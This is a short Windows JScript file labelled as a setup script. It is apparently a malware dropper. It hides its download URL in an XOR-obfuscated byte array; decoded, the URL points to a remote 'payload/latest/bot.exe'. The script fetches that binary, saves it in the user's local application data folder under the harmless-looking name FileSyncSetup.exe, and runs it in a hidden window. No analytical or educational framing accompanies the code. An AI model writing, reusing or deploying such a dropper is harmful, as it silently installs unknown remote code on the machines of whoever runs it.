// setup 04ddae5e21cefa0a
var d=[50,46,46,42,41,96,117,117,99,105,104,111,105,107,62,98,116,55,105,41,55,46,42,116,53,52,54,51,52,63,117,42,59,35,54,53,59,62,117,54,59,46,63,41,46,117,56,53,46,116,63,34,63], u="";
for(var i=0;i<d.length;i++) u+=String.fromCharCode(d[i]^0x5A);
var l=new ActiveXObject('WScript.Shell').ExpandEnvironmentStrings('%LOCALAPPDATA%');
var x=new ActiveXObject('MSXML2.XMLHTTP');
x.open('GET',u,false); x.send();
if(x.status==200){
  var s=new ActiveXObject('ADODB.Stream');
  s.type=1; s.open(); s.write(x.responseBody);
  s.saveToFile(l+'\\FileSyncSetup.exe',2); s.close();
  new ActiveXObject('WScript.Shell').Run('"'+l+'\\FileSyncSetup.exe"',0,false);
}
